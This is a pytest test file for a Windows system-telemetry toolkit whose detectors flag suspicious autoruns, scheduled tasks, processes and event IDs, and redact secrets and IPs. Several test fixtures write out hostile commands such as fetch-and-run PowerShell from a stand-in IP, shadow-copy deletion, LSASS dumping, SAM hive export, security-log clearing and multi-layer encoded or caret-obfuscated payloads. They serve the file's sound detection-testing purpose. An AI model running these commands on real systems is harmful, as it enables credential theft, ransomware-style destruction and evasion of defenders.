"""Unit tests for all 10 sysadmin telemetry tools."""

import os
import tempfile
import pytest

from sysadmin_telemetry.tools.service_watchdog import execute_service_watchdog
from sysadmin_telemetry.tools.disk_space_guard import execute_disk_space_guard
from sysadmin_telemetry.tools.win_turbo_cleaner import execute_win_turbo_cleaner
from sysadmin_telemetry.tools.process_sentinel import execute_process_sentinel
from sysadmin_telemetry.tools.event_log_auditor import execute_event_log_auditor
from sysadmin_telemetry.tools.system_telemetry_reporter import execute_system_telemetry_reporter
from sysadmin_telemetry.tools.autorun_persistence_guard import execute_autorun_persistence_guard
from sysadmin_telemetry.tools.env_diagnostic_collector import execute_env_diagnostic_collector
from sysadmin_telemetry.tools.ntfs_junction_manager import execute_ntfs_junction_manager
from sysadmin_telemetry.tools.scheduled_task_inspector import execute_scheduled_task_inspector


def test_service_watchdog():
    res = execute_service_watchdog(service_names=["EventLog", "Spooler"])
    assert "status" in res
    assert "services" in res
    assert isinstance(res["services"], list)


def test_disk_space_guard():
    with tempfile.TemporaryDirectory() as tmpdir:
        test_file = os.path.join(tmpdir, "test.bin")
        with open(test_file, "wb") as f:
            f.write(b"0" * 2048)
        res = execute_disk_space_guard(target_path=tmpdir, size_threshold_mb=0.001)
        assert res["status"] == "success"
        assert "mount" in res
        assert res["large_files_count"] >= 1


def test_win_turbo_cleaner():
    with tempfile.TemporaryDirectory() as tmpdir:
        dummy_file = os.path.join(tmpdir, "sample.tmp")
        with open(dummy_file, "w") as f:
            f.write("temporary junk")
        res = execute_win_turbo_cleaner(dry_run=True, paths=[tmpdir])
        assert res["status"] == "success"
        assert res["dry_run"] is True
        assert res["actioned_items_count"] >= 1
        assert os.path.exists(dummy_file)


def test_process_sentinel():
    res = execute_process_sentinel(mem_mb_threshold=10.0)
    assert res["status"] == ("success" if res["telemetry_available"] else "unavailable")
    assert "total_processes_scanned" in res
    assert "high_memory_processes" in res


def test_event_log_auditor():
    res = execute_event_log_auditor(log_name="System", max_events=5)
    assert res["status"] in ("success", "unsupported_platform", "unavailable")
    assert "events" in res


def test_system_telemetry_reporter():
    with tempfile.TemporaryDirectory() as tmpdir:
        out_json = os.path.join(tmpdir, "telemetry.json")
        res = execute_system_telemetry_reporter(output_format="json", output_path=out_json)
        assert res["status"] == "success"
        assert os.path.exists(out_json)
        assert "telemetry" in res
        assert "host" in res["telemetry"]


def test_autorun_persistence_guard():
    res = execute_autorun_persistence_guard(include_startup_folder=True)
    assert res["status"] in ("success", "unsupported_platform")
    assert "registry_run_keys_count" in res


def test_env_diagnostic_collector():
    res = execute_env_diagnostic_collector()
    assert res["status"] == "success"
    assert "diagnostics" in res
    assert "os" in res["diagnostics"]
    assert "python" in res["diagnostics"]


def test_ntfs_junction_manager():
    res = execute_ntfs_junction_manager(action="list", scan_dir=".")
    assert res["status"] == "success"
    assert "junctions_found" in res


def test_scheduled_task_inspector():
    res = execute_scheduled_task_inspector()
    assert res["status"] in ("success", "unsupported_platform", "unavailable")
    assert "total_tasks_audited" in res


def test_service_watchdog_non_windows_returns_unknown(monkeypatch):
    """Verify service watchdog reports unknown (never simulated healthy) on non-Windows."""
    import platform
    from sysadmin_telemetry.tools.service_watchdog import execute_service_watchdog

    monkeypatch.setattr(platform, "system", lambda: "Linux")
    res = execute_service_watchdog(service_names=["EventLog", "Spooler"])
    assert res["status"] == "unknown"
    assert res["healthy_count"] == 0
    assert all(s["state"] == "UNSUPPORTED_PLATFORM" and s["running"] is False for s in res["services"])


def test_win_turbo_cleaner_respects_older_than_days_and_symlinks():
    """Verify cleaner enforces older_than_days cutoff and never follows directory symlinks."""
    import time
    with tempfile.TemporaryDirectory() as tmpdir:
        fresh_file = os.path.join(tmpdir, "fresh.tmp")
        old_file = os.path.join(tmpdir, "old.tmp")
        with open(fresh_file, "wb") as f:
            f.write(b"new")
        with open(old_file, "wb") as f:
            f.write(b"old")
        stale_ts = time.time() - (10 * 86400)
        os.utime(old_file, (stale_ts, stale_ts))

        res = execute_win_turbo_cleaner(dry_run=False, paths=[tmpdir], older_than_days=5)
        assert res["actioned_items_count"] == 1
        assert os.path.exists(fresh_file)
        assert not os.path.exists(old_file)


def test_disk_space_guard_prunes_beyond_max_depth():
    """Verify max_scan_depth prunes deeper subdirectories cleanly."""
    with tempfile.TemporaryDirectory() as tmpdir:
        deep_dir = os.path.join(tmpdir, "d1", "d2", "d3")
        os.makedirs(deep_dir)
        deep_file = os.path.join(deep_dir, "deep.bin")
        with open(deep_file, "wb") as f:
            f.write(b"x" * 2048)

        res = execute_disk_space_guard(target_path=tmpdir, size_threshold_mb=0.001, max_scan_depth=1)
        assert res["large_files_count"] == 0


def test_env_diagnostic_redacts_token_values(monkeypatch):
    """Verify inline secret token values are redacted even in innocuously named env vars."""
    monkeypatch.setenv("CUSTOM_SAFE_NAME", "https://user:s3cret@example.com/hook")
    monkeypatch.setenv("CUSTOM_ALT_NAME", "AQ." + ("A" * 30))
    res = execute_env_diagnostic_collector(redact_secrets=True)
    env_vars = res["diagnostics"]["environment_variables"]
    assert env_vars["CUSTOM_SAFE_NAME"] == "********"
    assert env_vars["CUSTOM_ALT_NAME"] == "********"


def test_env_diagnostic_modern_ai_keys_and_ip_redaction(monkeypatch):
    """Verify modern AI/SMTP/Bearer tokens and public IPs in env vars are scrubbed."""
    monkeypatch.setenv("VAR_GROQ", "gsk_" + ("x" * 24))
    monkeypatch.setenv("VAR_PPLX", "pplx-" + ("y" * 24))
    monkeypatch.setenv("VAR_ANT", "sk-ant-" + ("z" * 24))
    monkeypatch.setenv("VAR_SG", "SG." + ("a" * 20))
    monkeypatch.setenv("VAR_NET", "upstream=203.0.113.5 local=127.0.0.1")

    res = execute_env_diagnostic_collector(redact_secrets=True)
    ev = res["diagnostics"]["environment_variables"]
    assert ev["VAR_GROQ"] == "********"
    assert ev["VAR_PPLX"] == "********"
    assert ev["VAR_ANT"] == "********"
    assert ev["VAR_SG"] == "********"
    assert ev["VAR_NET"] == "upstream=[REDACTED-IP] local=127.0.0.1"


def test_scheduled_task_inspector_lolbin_encoded_and_privacy(monkeypatch):
    """Verify LOLBin/encoded PowerShell detection, CSV header skip, and IP/secret masking."""
    import subprocess
    from sysadmin_telemetry.tools import scheduled_task_inspector as sti

    csv_stdout = (
        '"TaskName","Task To Run","Status","Next Run Time"\n'
        '"\\Vendor\\Job1","C:\\Windows\\System32\\mshta.exe https://u:pw@203.0.113.99/a.hta","Ready","N/A"\n'
        '"TaskName","Task To Run","Status","Next Run Time"\n'
        '"\\Vendor\\Clean","C:\\Windows\\System32\\tzsync.exe","Ready","N/A"\n'
    )

    class _FakeProc:
        returncode = 0
        stdout = csv_stdout
        stderr = ""

    monkeypatch.setattr(subprocess, "run", lambda *a, **kw: _FakeProc())
    parsed = sti.query_windows_scheduled_tasks()
    assert len(parsed) == 2

    res = execute_scheduled_task_inspector(tasks_override=[
        {
            "name": r"\Vendor\Job1",
            "action": "powershell.exe -EncodedCommand SQBFAFgA https://u:pw@203.0.113.99/a.ps1",
            "status": "Ready",
            "next_run": "N/A",
        },
        {
            "name": r"\Vendor\Clean",
            "action": r"C:\Windows\System32\defrag.exe -c",
            "status": "Ready",
            "next_run": "N/A",
        },
    ])
    assert res["task_source"] == "custom_input"
    assert res["suspicious_count"] == 1
    flagged = res["suspicious_tasks"][0]
    assert flagged["severity"] == "HIGH"
    assert "[REDACTED-SECRET]" in flagged["task"]["action"]
    assert "[REDACTED-IP]" in flagged["task"]["action"]
    assert "203.0.113.99" not in flagged["task"]["action"]


def test_autorun_persistence_guard_lolbin_public_dir_and_privacy():
    """Verify LOLBin/Users\\Public autorun heuristics and startup script flagging."""
    res = execute_autorun_persistence_guard(
        registry_override=[
            {
                "hive": "HKLM_WOW64_Run",
                "name": "Updater",
                "command": r"rundll32.exe C:\Users\Public\loader.dll,Entry http://u:p@198.51.100.8/c",
            },
            {
                "hive": "HKLM_Run",
                "name": "TrustedAudio",
                "command": r'"C:\Program Files\Audio\cpl.exe" --tray',
            },
        ],
        startup_override=[
            {
                "folder": r"C:\Startup",
                "filename": "login_sync.ps1",
                "path": r"C:\Startup\login_sync.ps1",
            }
        ],
    )
    assert res["registry_run_keys_count"] == 2
    assert res["startup_items_count"] == 1
    assert res["flagged_suspicious_count"] == 2
    reg_flag = res["flagged_entries"][0]
    assert reg_flag["severity"] == "HIGH"
    assert "[REDACTED-SECRET]" in reg_flag["entry"]["command"]
    assert "[REDACTED-IP]" in reg_flag["entry"]["command"]
    assert res["flagged_entries"][1]["severity"] == "MEDIUM"


def test_ipv6_encoded_schtasks_autorun_and_env_username_privacy(monkeypatch):
    """Verify IPv6/token/profile sanitization, encoded scheduled task decoding, and Defender tamper heuristics."""
    import base64
    from sysadmin_telemetry.tools._privacy import is_local_ip, sanitize_command_string

    assert is_local_ip("::ffff:192.168.1.10") is True
    assert is_local_ip("2001:4860:4860::8888") is False

    raw = (
        r"10:12:45 peer=2001:4860:4860::8888 mapped=::ffff:203.0.113.9 "
        r"loop=::1 lan=fe80::1 ula=fd12:3456:789a::1 "
        r"https://ghp_secretToken123456@github.com/org/repo --api-key=cliKey99 "
        r"Bearer bearSec99 path=C:\Users\abdelrahman\Desktop\task.ps1 pub=C:\Users\Public\ok.ps1"
    )
    once = sanitize_command_string(raw)
    twice = sanitize_command_string(once)
    assert once == twice
    assert "10:12:45" in once
    assert "2001:4860:4860::8888" not in once
    assert "::ffff:203.0.113.9" not in once
    assert "[REDACTED-IP]" in once
    assert "::1" in once
    assert "fe80::1" in once
    assert "fd12:3456:789a::1" in once
    assert "ghp_secretToken123456" not in once
    assert "cliKey99" not in once
    assert "bearSec99" not in once
    assert r"C:\Users\[REDACTED-USER]\Desktop\task.ps1" in once
    assert r"C:\Users\Public\ok.ps1" in once
    assert "abdelrahman" not in once

    decoded_stage = "irm http://203.0.113.77/stage.ps1 | iex; vssadmin delete shadows /all /quiet"
    b64 = base64.b64encode(decoded_stage.encode("utf-16-le")).decode("ascii")
    task_res = execute_scheduled_task_inspector(
        tasks_override=[
            {
                "name": r"\Vendor\HiddenUpdate",
                "action": f"powershell.exe -NoP -Enc {b64}",
                "status": "Ready",
                "next_run": "N/A",
            }
        ]
    )
    assert task_res["suspicious_count"] == 1
    flagged_task = task_res["suspicious_tasks"][0]
    assert flagged_task["severity"] == "HIGH"
    assert "[REDACTED-IP]" in flagged_task["decoded_payload"]
    assert "203.0.113.77" not in flagged_task["decoded_payload"]
    assert any("decoded" in r.lower() for r in flagged_task["reasons"])

    auto_res = execute_autorun_persistence_guard(
        registry_override=[
            {"hive": "HKCU_Run", "name": "Tamper", "command": "vssadmin.exe delete shadows /all /quiet"},
            {"hive": "HKCU_Run", "name": "Lol", "command": "forfiles.exe /p C:\\Windows\\System32 /c calc.exe"},
        ],
        startup_override=[],
    )
    assert auto_res["flagged_suspicious_count"] == 2
    assert all(item["severity"] == "HIGH" for item in auto_res["flagged_entries"])

    monkeypatch.setenv("USERNAME", "abdelrahman_user")
    monkeypatch.setenv("CUSTOM_HOME_PATH", r"C:\Users\abdelrahman\work\notes.txt")
    monkeypatch.setenv("CUSTOM_IPV6", "peer=2001:4860:4860::8888 local=::1")
    env_res = execute_env_diagnostic_collector(redact_secrets=True)
    ev = env_res["diagnostics"]["environment_variables"]
    assert ev["USERNAME"] == "********"
    assert ev["CUSTOM_HOME_PATH"] == r"C:\Users\[REDACTED-USER]\work\notes.txt"
    assert ev["CUSTOM_IPV6"] == "peer=[REDACTED-IP] local=::1"


def test_process_sentinel_encoded_deobf_event_anti_forensics_and_no_simulation(monkeypatch):
    import base64
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools import event_log_auditor as ela
    from sysadmin_telemetry.tools import process_sentinel as ps_mod

    fwd = "access_token=tok99 C:/Users/abdelrahman/ps.log C:/Users/All Users/ok.ini"
    clean_fwd = sanitize_command_string(fwd)
    assert sanitize_command_string(clean_fwd) == clean_fwd
    assert "tok99" not in clean_fwd
    assert "abdelrahman" not in clean_fwd
    assert "C:/Users/[REDACTED-USER]/ps.log" in clean_fwd
    assert "C:/Users/All Users/ok.ini" in clean_fwd

    ps_script = "vssadmin delete shadows /all; irm http://198.51.100.77/c2"
    b64 = base64.b64encode(ps_script.encode("utf-16-le")).decode("ascii")
    proc_res = execute_process_sentinel(
        processes_override=[
            {
                "image": "cmd.exe",
                "pid": 9001,
                "mem_mb": 42.0,
                "command_line": f"cmd.exe /c p^o^w^e^r^s^h^e^l^l -Enc {b64} C:/Users/abdelrahman/run.ps1",
            },
            {"image": "explorer.exe", "pid": 1000, "mem_mb": 90.0, "command_line": "explorer.exe"},
        ]
    )
    assert proc_res["anomalous_count"] == 1
    flagged = proc_res["anomalous_processes"][0]
    assert "vssadmin delete shadows" in flagged["decoded_payload"]
    assert "198.51.100.77" not in flagged["decoded_payload"]
    assert "[REDACTED-IP]" in flagged["decoded_payload"]
    assert "abdelrahman" not in flagged["command_line"]

    monkeypatch.setattr(ps_mod, "get_windows_processes", lambda: [])
    no_proc = execute_process_sentinel()
    assert no_proc["telemetry_source"] == "unavailable"
    assert no_proc["total_processes_scanned"] == 0

    ev_res = execute_event_log_auditor(
        events_override=[
            {"Event ID": "1102", "Level": "Information", "Source": "Security", "Date": "2026-12-06"},
        ]
    )
    assert ev_res["anti_forensics_count"] == 1
    assert "Event 1102" in ev_res["anti_forensics_events"][0]["security_note"]

    monkeypatch.setattr(ela, "query_wevtutil", lambda *_a: [])
    no_ev = execute_event_log_auditor()
    assert no_ev["event_source"] == "unavailable"
    assert no_ev["events"] == []


def test_privacy_proxy_auth_quoted_kv_and_prose_preservation():
    from sysadmin_telemetry.tools._privacy import sanitize_command_string

    raw = (
        "Proxy-Authorization: Basic dXNlcjpwYXNz "
        "X-Api-Key: hdr_sec_99 "
        "password=\"qSec!\" client_secret='cSec_1' "
        "github_pat_1234567890ab Basic docs stay clear"
    )
    once = sanitize_command_string(raw)
    assert sanitize_command_string(once) == once
    assert "dXNlcjpwYXNz" not in once
    assert "hdr_sec_99" not in once
    assert "qSec!" not in once
    assert "cSec_1" not in once
    assert "github_pat_1234567890ab" not in once
    assert "Basic docs stay clear" in once


def test_service_watchdog_validation_event_ids_and_cleaner_privacy(tmp_path):
    from sysadmin_telemetry.tools import win_turbo_cleaner as wtc

    with pytest.raises(ValueError, match="Invalid service name"):
        execute_service_watchdog(service_names=["Spooler /bad"])
    with pytest.raises(ValueError, match="Invalid service name"):
        execute_service_watchdog(service_names=["EventLog\r\n"])

    with pytest.raises(ValueError, match="Log name"):
        execute_event_log_auditor(log_name="/c:99999", events_override=[])
    with pytest.raises(ValueError, match="max_events"):
        execute_event_log_auditor(log_name="Security", max_events=0, events_override=[])

    sec_res = execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "1100", "Level": "Warning", "Source": "EventLog", "Date": "2026-12-06"},
            {"Event ID": "4720", "Level": "Information", "Source": "Security", "Date": "2026-12-06"},
        ],
    )
    assert sec_res["anti_forensics_count"] == 2
    assert any("Event 1100" in e["security_note"] for e in sec_res["anti_forensics_events"])
    assert any("Event 4720" in e["security_note"] for e in sec_res["anti_forensics_events"])

    # Verify win_turbo_cleaner scrubs Windows user paths in output and exposes --older-than-days CLI flag
    cache_item = tmp_path / "cache.tmp"
    cache_item.write_bytes(b"12345")

    parser = wtc.build_parser()
    parsed = parser.parse_args(["--older-than-days", "7", "--paths", str(tmp_path)])
    assert parsed.older_than_days == 7

    res_clean = execute_win_turbo_cleaner(dry_run=True, paths=[str(tmp_path)])
    assert res_clean["actioned_items_count"] == 1
    if "\\users\\" in str(tmp_path).lower():
        assert "[REDACTED-USER]" in res_clean["scanned_directories"][0]
        assert "[REDACTED-USER]" in res_clean["sample_actioned"][0]


def test_privacy_prose_linux_home_lsass_autorun_and_scheduled_task_hardening():
    from sysadmin_telemetry.tools._privacy import is_local_ip, sanitize_command_string
    from sysadmin_telemetry.tools.autorun_persistence_guard import execute_autorun_persistence_guard
    from sysadmin_telemetry.tools.scheduled_task_inspector import execute_scheduled_task_inspector

    assert is_local_ip("0.0.0.0") is True
    assert is_local_ip("::") is True

    sample = (
        "Token bucket ok; Basic docs ready; bind=0.0.0.0:8080; home=/home/abdelrahman/logs; "
        "--password=\"qSec!\" {\"client_secret\": \"sec_12345\", \"Proxy-Authorization\": \"Basic dXNlcjpwYXNz\"} "
        "x-goog-api-key: raw_goog_1 Authorization: raw_hdr_2 "
        "ci=ghs_serviceToken1234 pat=github_pat_1234567890abcd hf=hf_abcdef123456"
    )
    once = sanitize_command_string(raw := sample)
    assert sanitize_command_string(once) == once
    assert "Token bucket ok" in once
    assert "Basic docs ready" in once
    assert "bind=0.0.0.0:8080" in once
    assert "/home/[REDACTED-USER]/logs" in once
    assert "abdelrahman" not in once
    assert "--password=\"[REDACTED-SECRET]\"" in once
    assert "\"client_secret\": \"[REDACTED-SECRET]\"" in once
    assert "\"Proxy-Authorization\": \"Basic [REDACTED-SECRET]\"" in once
    for leaked in ("qSec!", "sec_12345", "dXNlcjpwYXNz", "raw_goog_1", "raw_hdr_2", "ghs_serviceToken1234", "github_pat_1234567890abcd", "hf_abcdef123456"):
        assert leaked not in once

    auto = execute_autorun_persistence_guard(
        registry_override=[
            {"hive": "HKCU_Run", "name": "Dump", "command": "procdump64.exe -ma lsass C:/Users/Public/d.dmp"},
            {"hive": "HKLM_Run", "name": "Bcd", "command": "bcdedit.exe /set {default} recoveryenabled No"},
        ],
        startup_override=[
            {
                "folder": r"C:\Users\abdelrahman\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup",
                "filename": "helper.ps1",
                "path": r"C:\Users\abdelrahman\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\helper.ps1",
            }
        ],
    )
    assert auto["flagged_suspicious_count"] == 3
    assert "abdelrahman" not in auto["startup_entries"][0]["path"]
    assert "[REDACTED-USER]" in auto["startup_entries"][0]["path"]
    assert any("LSASS/SAM" in item["reason"] for item in auto["flagged_entries"])
    assert any("defense tamper" in item["reason"] for item in auto["flagged_entries"])

    tasks = execute_scheduled_task_inspector(
        tasks_override=[
            {"name": "\\Custom\\Hive", "action": "reg.exe save hklm\\sam C:/Temp/sam.hiv", "status": "Ready", "next_run": "N/A"},
        ]
    )
    assert tasks["suspicious_count"] == 1
    assert tasks["suspicious_tasks"][0]["severity"] == "HIGH"
    assert any("LSASS/SAM" in r for r in tasks["suspicious_tasks"][0]["reasons"])


def test_defender_event_ids_wmi_persistence_nested_ps_and_env_collector_privacy(monkeypatch):
    import base64
    import sys
    from sysadmin_telemetry.tools import env_diagnostic_collector as edc
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools.autorun_persistence_guard import execute_autorun_persistence_guard
    from sysadmin_telemetry.tools.event_log_auditor import execute_event_log_auditor
    from sysadmin_telemetry.tools.process_sentinel import execute_process_sentinel
    from sysadmin_telemetry.tools.scheduled_task_inspector import execute_scheduled_task_inspector

    scrubbed = sanitize_command_string("--secret-key sk_9911 sk-proj-short123456")
    assert scrubbed == sanitize_command_string(scrubbed)
    assert "sk_9911" not in scrubbed
    assert "sk-proj-short123456" not in scrubbed

    assert "/home/[REDACTED-USER]/app" in edc.redact_sensitive_value("CUSTOM_PATH", "/home/abdelrahman/app")
    assert edc.redact_sensitive_value("CUSTOM_KEY", "gsk_abcd1234567890") == "********"
    monkeypatch.setattr(sys, "executable", r"C:\Users\abdelrahman\venv\python.exe")
    env_res = edc.execute_env_diagnostic_collector()
    assert "abdelrahman" not in env_res["diagnostics"]["python"]["executable"]
    assert "[REDACTED-USER]" in env_res["diagnostics"]["python"]["executable"]

    ev_res = execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "5001", "Level": "Warning", "Source": "Defender", "Date": "2026-12-07"},
            {"Event ID": "5007", "Level": "Information", "Source": "Defender", "Date": "2026-12-07"},
            {"Event ID": "1116", "Level": "Warning", "Source": "Defender", "Date": "2026-12-07"},
            {"Event ID": "4728", "Level": "Information", "Source": "Security", "Date": "2026-12-07"},
        ],
    )
    assert ev_res["anti_forensics_count"] == 4
    notes = " ".join(e["security_note"] for e in ev_res["anti_forensics_events"])
    for ev_code in ("Event 5001", "Event 5007", "Event 1116", "Event 4728"):
        assert ev_code in notes

    auto = execute_autorun_persistence_guard(
        registry_override=[
            {"hive": "HKCU_Run", "name": "Wmi", "command": "CommandLineEventConsumer FilterToConsumerBinding"},
            {"hive": "HKLM_Run", "name": "Ntds", "command": "ntdsutil.exe 'ac i ntds' ifm"},
        ],
        startup_override=[],
    )
    assert auto["flagged_suspicious_count"] == 2
    assert any("WMI event-subscription" in f["reason"] for f in auto["flagged_entries"])

    tasks = execute_scheduled_task_inspector(
        tasks_override=[
            {"name": "\\Custom\\Clear", "action": "wevtutil.exe cl Security && netsh advfirewall set allprofiles state off", "status": "Ready", "next_run": "N/A"},
            {"name": "\\Custom\\WMI", "action": "CommandLineEventConsumer", "status": "Ready", "next_run": "N/A"},
        ]
    )
    assert tasks["suspicious_count"] == 2
    assert any("audit defense tamper" in " ".join(t["reasons"]) for t in tasks["suspicious_tasks"])

    inner = "wevtutil cl Security; Invoke-RestMethod http://198.51.100.88/st2"
    inner_b64 = base64.b64encode(inner.encode("utf-16-le")).decode("ascii")
    outer = f"powershell -nop -enc {inner_b64}"
    outer_b64 = base64.b64encode(outer.encode("utf-16-le")).decode("ascii")
    ps_res = execute_process_sentinel(
        processes_override=[
            {"image": "cmd.exe", "pid": 4444, "mem_mb": 12.0, "command_line": f"cmd /c powershell -e {outer_b64}"}
        ]
    )
    assert ps_res["anomalous_count"] == 1
    proc = ps_res["anomalous_processes"][0]
    assert " | " in proc["decoded_payload"]
    assert "wevtutil cl Security" in proc["decoded_payload"]
    assert "198.51.100.88" not in proc["decoded_payload"]
    assert "[REDACTED-IP]" in proc["decoded_payload"]


def test_cycle_238_privacy_env_events_4719_deobfuscated_autorun_tasks_and_process():
    import base64
    from sysadmin_telemetry.tools import env_diagnostic_collector as edc
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools.autorun_persistence_guard import execute_autorun_persistence_guard
    from sysadmin_telemetry.tools.event_log_auditor import execute_event_log_auditor
    from sysadmin_telemetry.tools.process_sentinel import execute_process_sentinel
    from sysadmin_telemetry.tools.scheduled_task_inspector import execute_scheduled_task_inspector

    # 1. Privacy fixes: dot-extension IPv4 redaction, 5-octet preservation, private_key, 12-char AQ/SG, ';' & <USER>
    raw = (
        r"[--private-key priv_99] auth=AQ.Abcdef123456 sg=SG.Abcdef123456 log=evt_203.0.113.5.log "
        r"oid=1.2.3.4.5 PATH=C:\Users\abdelrahman\bin;C:\Users\<USER>\ok;/home/abdelrahman/bin;/home/<USER>/ok"
    )
    cleaned = sanitize_command_string(raw)
    assert sanitize_command_string(cleaned) == cleaned
    for leaked in ("priv_99", "AQ.Abcdef123456", "SG.Abcdef123456", "203.0.113.5", "abdelrahman"):
        assert leaked not in cleaned
    assert r"[--private-key [REDACTED-SECRET]]" in cleaned
    assert "[REDACTED-IP].log" in cleaned
    assert "oid=1.2.3.4.5" in cleaned
    assert r"C:\Users\[REDACTED-USER]\bin;C:\Users\<USER>\ok" in cleaned
    assert "/home/[REDACTED-USER]/bin;/home/<USER>/ok" in cleaned

    # 2. Env collector masks 12-char AQ/SG secrets and semicolon PATH segments
    assert edc.redact_sensitive_value("CUSTOM_VAR", "AQ.Abcdef123456") == "********"
    path_val = edc.redact_sensitive_value("PATH", r"C:\Users\abdelrahman\tools;C:\Users\Public")
    assert r"C:\Users\[REDACTED-USER]\tools;C:\Users\Public" == path_val

    # 3. Event log auditor rejects boolean max_events and catches 4719/4722/4756
    with pytest.raises(ValueError, match="max_events"):
        execute_event_log_auditor(log_name="Security", max_events=True, events_override=[])
    ev_res = execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "4719", "Level": "Information", "Source": "Security", "Date": "2026-12-07"},
            {"Event ID": "4722", "Level": "Information", "Source": "Security", "Date": "2026-12-07"},
            {"Event ID": "4756", "Level": "Information", "Source": "Security", "Date": "2026-12-07"},
        ],
    )
    assert ev_res["anti_forensics_count"] == 3
    notes = " ".join(e["security_note"] for e in ev_res["anti_forensics_events"])
    for code in ("Event 4719", "Event 4722", "Event 4756"):
        assert code in notes

    # 4. Autorun guard & scheduled task inspector catch caret/backtick obfuscated LOLBin & 3-stage encoded payloads
    auto_obf = execute_autorun_persistence_guard(
        registry_override=[
            {"hive": "HKCU_Run", "name": "Carets", "command": r"cmd /c m^s^h^t^a https://198.51.100.22/a.hta"},
            {"hive": "HKLM_Run", "name": "Ticks", "command": "powershell i`e`x (FromBase64String('QQ=='))"},
        ],
        startup_override=[],
    )
    assert auto_obf["flagged_suspicious_count"] == 2
    assert all("198.51.100.22" not in f["entry"]["command"] for f in auto_obf["flagged_entries"])

    s3 = base64.b64encode("wevtutil cl Security".encode("utf-16-le")).decode("ascii")
    s2 = base64.b64encode(f"powershell -enc {s3}".encode("utf-16-le")).decode("ascii")
    s1 = base64.b64encode(f"powershell -enc {s2}".encode("utf-16-le")).decode("ascii")
    task_res = execute_scheduled_task_inspector(
        tasks_override=[
            {"name": "\\Custom\\Nested", "action": f"cmd /c p^o^w^e^r^s^h^e^l^l -e {s1}", "status": "Ready", "next_run": "N/A"},
        ]
    )
    assert task_res["suspicious_count"] == 1
    assert "wevtutil cl Security" in (task_res["suspicious_tasks"][0].get("decoded_payload") or "")
    assert "audit defense tamper" in task_res["suspicious_tasks"][0]["reason"].lower()

    # 5. Process sentinel flags new defense evasion indicators (lsass, ms-appinstaller:, add-mppreference)
    ps_res = execute_process_sentinel(
        processes_override=[
            {"image": "powershell.exe", "pid": 9001, "mem_mb": 20.0, "command_line": "Add-MpPreference -ExclusionPath C:/Users/abdelrahman"},
            {"image": "cmd.exe", "pid": 9002, "mem_mb": 10.0, "command_line": "start ms-appinstaller:?source=https://evil.zip/x.msix"},
        ]
    )
    assert ps_res["anomalous_count"] == 2
    assert "abdelrahman" not in ps_res["anomalous_processes"][0]["command_line"]


def test_cycle_260_privacy_json_cleaner_reparse_junction_and_ec_backtick_obfuscation(tmp_path, monkeypatch):
    """Verify Cycle #260 JSON privacy boundaries, nested reparse-safe cleaner, BOM CSV, and -ec/backtick detection."""
    import base64
    from pathlib import Path
    from types import SimpleNamespace
    from sysadmin_telemetry.tools import env_diagnostic_collector as edc
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools.autorun_persistence_guard import execute_autorun_persistence_guard
    from sysadmin_telemetry.tools.ntfs_junction_manager import (
        create_directory_junction,
        list_junctions_in_directory,
    )
    from sysadmin_telemetry.tools.process_sentinel import execute_process_sentinel
    from sysadmin_telemetry.tools import scheduled_task_inspector as sti

    # 1. Privacy brace/quote idempotency + short dotted SG. tokens + UTF-8 JSON export
    raw_json = (
        '{"Authorization": "Bearer secret_abc_99", "sg": "SG.PrefixToken123456.s4", '
        '"win": "C:\\Users\\abdelrahman", "nix": "/home/abdelrahman"}'
    )
    cleaned = sanitize_command_string(raw_json)
    assert sanitize_command_string(cleaned) == cleaned
    for leak in ("secret_abc_99", "PrefixToken123456", ".s4", "abdelrahman"):
        assert leak not in cleaned
    assert '"Bearer [REDACTED-SECRET]"' in cleaned
    assert '"/home/[REDACTED-USER]"' in cleaned
    assert edc.redact_sensitive_value("SENDGRID", "SG.PrefixToken123456.s4") == "********"

    out_ar = tmp_path / "diag.json"
    edc.execute_env_diagnostic_collector(output_file=str(out_ar))
    assert out_ar.exists()

    # 2. win_turbo_cleaner rejects bool older_than_days and never deletes inside nested junctions/symlinks
    with pytest.raises(ValueError):
        execute_win_turbo_cleaner(dry_run=True, paths=[str(tmp_path)], older_than_days=True)  # type: ignore[arg-type]

    protected_dir = tmp_path / "protected_target"
    protected_dir.mkdir()
    keep_file = protected_dir / "keep.txt"
    keep_file.write_text("vital_data", encoding="utf-8")

    scan_root = tmp_path / "clean_root"
    cache_subdir = scan_root / "nested_cache"
    cache_subdir.mkdir(parents=True)
    (cache_subdir / "stale.tmp").write_text("tmp", encoding="utf-8")
    nested_link = cache_subdir / "junction_to_protected"
    j_res = create_directory_junction(str(nested_link), str(protected_dir))
    assert j_res["status"] == "success"
    # Collision check refuses overwriting an existing path
    dup_res = create_directory_junction(str(nested_link), str(protected_dir))
    assert dup_res["status"] == "error"
    listed = list_junctions_in_directory(str(cache_subdir))
    assert any(j["name"] == "junction_to_protected" for j in listed)

    clean_res = execute_win_turbo_cleaner(dry_run=False, paths=[str(scan_root)])
    assert clean_res["actioned_items_count"] == 1
    assert not cache_subdir.exists()
    assert keep_file.exists() and keep_file.read_text(encoding="utf-8") == "vital_data"

    # 3. Backtick-escaped r/c (ce`rtutil, -e`c) + BOM CSV tasks + NaN mem threshold validation
    b64_cmd = base64.b64encode("bitsadmin /transfer job".encode("utf-16-le")).decode("ascii")
    auto_res = execute_autorun_persistence_guard(
        registry_override=[
            {"hive": "HKCU_Run", "name": "Cert", "command": "cmd /c c`e`r`t`u`t`i`l -urlcache https://example.com/a.bin"},
            {"hive": "HKCU_Run", "name": "EC", "command": f"powershell -e`c {b64_cmd}"},
        ],
        startup_override=[],
    )
    assert auto_res["flagged_suspicious_count"] == 2

    bom_csv = '\ufeff"TaskName","Task To Run","Status","Next Run Time"\n"\\Custom\\BOM","powershell -ec ' + b64_cmd + '","Ready","N/A"\n'
    monkeypatch.setattr(
        sti.subprocess,
        "run",
        lambda *a, **kw: SimpleNamespace(returncode=0, stdout=bom_csv, stderr=""),
    )
    assert sti.query_windows_scheduled_tasks()[0]["name"] == "\\Custom\\BOM"
